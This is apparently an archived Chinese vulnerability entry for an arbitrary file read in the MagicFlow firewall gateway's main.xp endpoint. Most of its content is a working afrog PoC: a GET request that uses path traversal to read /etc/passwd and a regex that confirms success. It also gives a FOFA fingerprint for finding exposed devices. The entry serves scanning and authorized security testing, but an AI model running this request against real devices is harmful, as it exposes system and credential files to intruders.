---
title: 'magicflow-main-xp-file-read: MagicFlow 防火墙网关 main.xp 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: MagicFlow防火墙网关
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/magicflow-main-xp-file-read.yaml
biupoc_url: https://poc.biu.life/ti/na-NACxtWR1yxTkIes8o9FWmPq9jl0jYkrARVJryswE4ogb9ZE-GNeyvWIylnW_SxaXsACskDz6fJxuvAlUYUsI9zYKUHRqkq3xb8uTnxb8BHHcR6f4jK5LVUBWXunvt5lvz1CQQV8QEUSQaUw
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/MagicFlow-%E9%98%B2%E7%81%AB%E5%A2%99%E7%BD%91%E5%85%B3-main.xp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/MagicFlow/MagicFlow%20%E9%98%B2%E7%81%AB%E5%A2%99%E7%BD%91%E5%85%B3%20main.xp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.saury.net/1833.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/_book/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/MagicFlow/MagicFlow%20%E9%98%B2%E7%81%AB%E5%A2%99%E7%BD%91%E5%85%B3%20main.xp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html?hash=zE0KEPGJ
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/MagicFlow/MagicFlow%20%E9%98%B2%E7%81%AB%E5%A2%99%E7%BD%91%E5%85%B3%20main.xp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md?hash=6b2qz0V8
---

# magicflow-main-xp-file-read: MagicFlow 防火墙网关 main.xp 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/na-NACxtWR1yxTkIes8o9FWmPq9jl0jYkrARVJryswE4ogb9ZE-GNeyvWIylnW_SxaXsACskDz6fJxuvAlUYUsI9zYKUHRqkq3xb8uTnxb8BHHcR6f4jK5LVUBWXunvt5lvz1CQQV8QEUSQaUw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MagicFlow防火墙网关
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

MagicFlow 防火墙网关 main.xp 存在任意文件读取漏洞，攻击者通过构造特定的Url获取敏感文件fofa: app="MSA/1.0"

## PoC

```yaml
id: magicflow-main-xp-file-read

info:
  name: MagicFlow 防火墙网关 main.xp 任意文件读取漏洞
  author: zan8in
  severity: high
  description: |-
    MagicFlow 防火墙网关 main.xp 存在任意文件读取漏洞，攻击者通过构造特定的Url获取敏感文件
    fofa: app="MSA/1.0"
  tags: magicflow,file-read
  created: 2025/03/27

rules:
  r0:
    request:
      method: GET
      path: /msa/main.xp?Fun=msaDataCenetrDownLoadMore+delflag=1+downLoadFileName=msagroup.txt+downLoadFile=../etc/passwd
    expression: response.status == 200 &&  "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0()
```

独立文件：[`pocs/2025/2025_magicflow-main-xp-file-read-magicflow-防火墙网关-main-xp-任意文件读取漏洞.yaml`](../../pocs/2025/2025_magicflow-main-xp-file-read-magicflow-防火墙网关-main-xp-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/magicflow-main-xp-file-read.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/MagicFlow-%E9%98%B2%E7%81%AB%E5%A2%99%E7%BD%91%E5%85%B3-main.xp-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/MagicFlow/MagicFlow%20%E9%98%B2%E7%81%AB%E5%A2%99%E7%BD%91%E5%85%B3%20main.xp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://www.saury.net/1833.html
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/_book/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/MagicFlow/MagicFlow%20%E9%98%B2%E7%81%AB%E5%A2%99%E7%BD%91%E5%85%B3%20main.xp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html?hash=zE0KEPGJ
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/MagicFlow/MagicFlow%20%E9%98%B2%E7%81%AB%E5%A2%99%E7%BD%91%E5%85%B3%20main.xp%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md?hash=6b2qz0V8
